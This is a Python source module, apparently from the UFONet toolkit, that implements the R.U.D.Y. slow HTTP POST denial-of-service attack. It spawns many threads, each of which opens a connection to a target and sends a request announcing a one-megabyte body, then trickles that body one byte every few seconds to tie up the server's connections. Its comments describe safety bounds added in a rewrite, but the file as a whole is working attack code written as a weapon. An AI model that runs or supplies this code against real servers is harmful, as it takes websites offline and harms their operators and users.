#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
This file is part of the UFONet project, https://ufonet.03c8.net

Copyright (c) 2013/2026 | psy <epsylon@riseup.net>

You should have received a copy of the GNU General Public License along
with UFONet; if not, write to the Free Software Foundation, Inc., 51
Franklin St, Fifth Floor, Boston, MA  02110-1301  USA
"""
from core.mods._http_attack import (
    AttackError,
    MAX_CONCURRENCY,
    MAX_DURATION,
    AttackStats,
    SocketRegistry,
    bounded_int,
    close_socket,
    effective_concurrency,
    load_user_agents,
    make_tls_context,
    parse_target,
    resolve_target,
)
import random
import socket
import ssl
import threading
import time

# UFONet Slow HTTP POST Body (R.U.D.Y.)
# The sibling of LORIS/SLOWREAD that starves the target of connections instead
# of bandwidth: the request declares a large Content-Length and the body is
# trickled one byte per interval.
#
# The historical count-based weapon.  It keeps its original
# "rounds = number of links" semantics and still returns as soon as the links
# are engaged, but the implementation was rewritten because the old one:
#   * trickled bytes forever inside a daemon thread that was never joined,
#   * never closed its socket on the normal path,
#   * never verified TLS (it forced CERT_NONE),
#   * had no private/special-target guard.
#
# The new version bounds every link to a maximum lifetime, verifies TLS by
# default, closes every socket it owns and refuses private/special targets
# unless the operator explicitly opts in.

DEFAULT_DELAY = 5 # seconds between body bytes (per connection)
DEFAULT_CONTENT_LENGTH = 1048576


def slow_post(ip, port, delay=DEFAULT_DELAY, stop_event=None, strict_tls=True,
              socket_registry=None, stats=None, content_length=DEFAULT_CONTENT_LENGTH,
              max_seconds=MAX_DURATION, server_name=None):
    """Open one connection and trickle a never-completing POST body."""
    sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    sock.settimeout(10)
    try:
        sock.connect((ip, port))
        if socket_registry is not None:
            socket_registry.register(sock)
        if port == 443:
            ctx = make_tls_context(strict_tls)
            sock = ctx.wrap_socket(sock, server_hostname=server_name or ip)
        user_agent = random.choice(load_user_agents()).strip()
        body = ("POST / HTTP/1.1\r\nHost: " + str(server_name or ip) +
                "\r\nUser-Agent: " + user_agent +
                "\r\nContent-Type: application/x-www-form-urlencoded\r\n" +
                "Content-Length: " + str(content_length) + "\r\nConnection: keep-alive\r\n\r\n")
        sock.sendall(body.encode())
    except Exception:
        if socket_registry is not None:
            socket_registry.unregister(sock)
        close_socket(sock)
        return 0
    n = 0
    deadline = time.monotonic() + max(1.0, float(max_seconds))
    try:
        while True: # trickle one byte; the target waits for the body
            if stop_event is not None and stop_event.is_set():
                break
            if time.monotonic() >= deadline:
                break
            sock.sendall(b"A")
            n = n + 1
            if stats is not None:
                stats.increment("bytes")
            if stop_event is not None:
                if stop_event.wait(delay):
                    break
            else:
                time.sleep(delay)
    except (OSError, socket.error, ssl.SSLError):
        pass
    finally:
        if socket_registry is not None:
            socket_registry.unregister(sock)
        close_socket(sock)
    return n


class RUDY(object):
    def __init__(self, strict_tls=True, allow_private=False, max_seconds=MAX_DURATION):
        self.strict_tls = bool(strict_tls)
        self.allow_private = bool(allow_private)
        self.max_seconds = max(1.0, min(float(max_seconds), float(MAX_DURATION)))
        self.stop_event = threading.Event()
        self.socket_registry = SocketRegistry()
        self.stats = AttackStats()

    def attacking(self, target, rounds):
        print("[Info] [AI] Slow HTTP POST Body (R.U.D.Y.) is ready to fire: [" , rounds, "links ]")
        try:
            parsed = parse_target(target)
            resolved = resolve_target(
                parsed,
                allow_private=getattr(self, 'allow_private', False),
            )
        except AttackError as exc:
            print("[Error] [AI] [RUDY] Invalid target -> [" + str(exc) + "]")
            return
        host = resolved.target.host
        port = resolved.target.port
        address = resolved.addresses[0][3]
        total = max(1, int(rounds))
        concurrency = effective_concurrency(
            bounded_int(total, 'rounds', 1, MAX_CONCURRENCY))
        stop_event = self.stop_event
        socket_registry = self.socket_registry
        stats = self.stats
        threads = []
        for index in range(total):
            thread = threading.Thread(
                target=self._link,
                args=(address, port, index, stop_event, socket_registry, stats, host),
                daemon=True)
            thread.start()
            threads.append(thread)
            print("[Info] [AI] [RUDY] Engaging 'slow POST' ["+str(index+1)+"] -> [STRANGLING!]")
        # The links stay open in the background, exactly as before, but they
        # are now bounded and every socket is released when they end.
        supervisor = threading.Thread(
            target=self._supervise,
            args=(threads,),
            daemon=True)
        supervisor.start()

    def _supervise(self, threads):
        """Wait for the links and release every socket they own."""
        for thread in threads:
            thread.join(timeout=self.max_seconds)
        self.stop_event.set()
        self.socket_registry.close_all()
        print("[Info] [AI] [RUDY] Complete: bytes=" + str(self.stats.get("bytes")))

    def _link(self, ip, port, index, stop_event, socket_registry, stats, server_name):
        try:
            slow_post(
                ip,
                port,
                delay=DEFAULT_DELAY,
                stop_event=stop_event,
                strict_tls=getattr(self, 'strict_tls', True),
                socket_registry=socket_registry,
                stats=stats,
                max_seconds=self.max_seconds,
                server_name=server_name,
            )
        except Exception:
            pass
